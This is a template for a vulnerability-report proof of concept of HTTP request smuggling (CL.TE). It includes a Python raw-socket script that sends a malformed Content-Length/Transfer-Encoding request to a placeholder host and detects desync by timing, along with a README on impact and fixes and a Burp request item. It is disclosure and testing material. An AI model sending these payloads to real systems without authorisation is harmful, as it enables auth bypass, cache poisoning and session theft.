---
type: http_smuggling
---

# HTTP Request Smuggling PoC Template

> Smuggling requires raw socket control. **`requests` and `curl` cannot
> reproduce it** because they normalize headers before sending. This PoC
> uses Python's `socket` module directly. Confirmation prefers the
> *timing oracle* (signal-a) over victim capture (signal-c) for ethical
> reasons.

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
#
# Wrapper that runs poc.py — actual smuggling logic is in Python because
# raw socket headers must be byte-perfect.
set -euo pipefail
exec python3 "$(dirname "$0")/poc.py" "$@"
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

HTTP Request Smuggling on {TARGET_HOST}.
Detects desync via TIMING — a CL.TE smuggle with an unfinished chunk
makes the front-end wait for missing body bytes; a sane (TE-only) probe
returns immediately.
"""
import socket
import ssl
import statistics
import sys
import time

HOST = "{TARGET_HOST}"
PORT = 443
PATH = "/"

# CL.TE: front uses CL=4, back uses TE; back consumes "12\r\n" then
# expects 0x12 = 18 more bytes of chunk data, which we never send → back
# waits for next request's bytes; front considers the request done.
SMUGGLE = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Length: 4\r\n"
    "Transfer-Encoding: chunked\r\n"
    "\r\n"
    "12\r\n"
    "GSMUG"   # only 4 bytes of body — front-end completes here
)

# Control: same as SMUGGLE but with the full chunk data so back-end is
# satisfied and no desync occurs.
CONTROL = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Length: 27\r\n"
    "Transfer-Encoding: chunked\r\n"
    "\r\n"
    "12\r\n"
    "GSMUG benign body x\r\n"
    "0\r\n"
    "\r\n"
)


def send_raw(payload: str, timeout: float = 30.0) -> float:
    ctx = ssl.create_default_context()
    t0 = time.time()
    with socket.create_connection((HOST, PORT), timeout=timeout) as s:
        with ctx.wrap_socket(s, server_hostname=HOST) as ss:
            ss.sendall(payload.encode("latin-1"))
            try:
                ss.settimeout(timeout)
                while True:
                    chunk = ss.recv(4096)
                    if not chunk:
                        break
            except socket.timeout:
                pass
    return time.time() - t0


def main() -> int:
    print(f"[+] target {HOST}:{PORT}{PATH}")

    print("[+] control probe (well-formed chunked) x3")
    ctrl_times = [send_raw(CONTROL, timeout=10) for _ in range(3)]
    ctrl_med = statistics.median(ctrl_times)
    print(f"    times={['%.2f' % t for t in ctrl_times]}  median={ctrl_med:.2f}s")

    print("[+] smuggle probe (CL.TE, missing chunk bytes) x3")
    smug_times = [send_raw(SMUGGLE, timeout=35) for _ in range(3)]
    smug_med = statistics.median(smug_times)
    print(f"    times={['%.2f' % t for t in smug_times]}  median={smug_med:.2f}s")

    delta = smug_med - ctrl_med
    print(f"\n[+] median delta = {delta:.2f}s")

    if delta >= 25.0:
        print("[VULNERABLE] CL.TE smuggle detected — back-end stalls waiting for missing chunk bytes")
        print("Recommended next step: run smuggler.py / Burp Smuggler for victim-capture confirmation")
        return 0
    print("[NOT_VULNERABLE] no significant timing delta; CL+TE likely rejected or normalized")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: HTTP Request Smuggling (CL.TE)
**Endpoint**: `POST {ENDPOINT}` (raw, HTTP/1.1)
**Host**: `{TARGET_HOST}`
**Severity**: {SEVERITY}
**Reported**: {TIMESTAMP}

## Summary

The front-end and back-end servers in front of `{TARGET_HOST}` disagree
on which header (`Content-Length` vs `Transfer-Encoding: chunked`)
delimits a request body. The PoC sends a CL.TE-shaped request whose
TE-chunk advertises 18 more bytes than the body actually contains; the
front-end completes the request after `Content-Length: 4` bytes, while
the back-end keeps waiting for the chunk to finish. The resulting stall
(≥ 25s, vs ~1s for a well-formed control) is the timing oracle for
desync.

This PoC intentionally stops at the timing channel and does **not**
attempt victim-request capture, which would risk reading another user's
data.

## Reproduction

### Prerequisites

- Python 3 (no third-party libraries required)

### Steps

1. Run `python3 poc.py`.
2. Compare the median latency of the **control** vs the **smuggle**
   probe. A delta ≥ 25s confirms the front-end stall.
3. (Optional, with permission) Use Burp HTTP Request Smuggler or
   `smuggler.py` to escalate to a victim-capture / cache-poisoning PoC.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Auth bypass** by smuggling a `GET /admin` that reuses the next
  victim's `Authorization` header.
- **Cache poisoning** by smuggling a request whose response replaces a
  cached static asset.
- **Victim request capture**, leaking session cookies and CSRF tokens.
- **WAF / ACL bypass** since the smuggled request never traverses the
  front-end's policy engine.

## Suggested Fix

1. Use the **same HTTP parser** on front-end and back-end (e.g. nginx
   on both, or HAProxy in `option http-buffer-request` mode with strict
   parsing).
2. Reject any request with both `Content-Length` and `Transfer-Encoding`
   headers (`400 Bad Request`).
3. Validate that `Transfer-Encoding: chunked` is the only TE token; reject
   `chunked, identity` or duplicate TE headers.
4. Prefer end-to-end **HTTP/2** between front-end and back-end so the
   ambiguous CL/TE framing is unavailable.
5. Disable connection reuse on the front-back link if downgrade is the
   only option (mitigates response-queue desync).
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}/</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>POST</method>
    <path>/</path>
    <request base64="false"><![CDATA[POST / HTTP/1.1
Host: {TARGET_HOST}
Content-Length: 4
Transfer-Encoding: chunked

12
GSMUG]]></request>
    <comment>HTTP smuggling — CL.TE timing probe; expect ≥25s stall vs control</comment>
  </item>
</items>
```
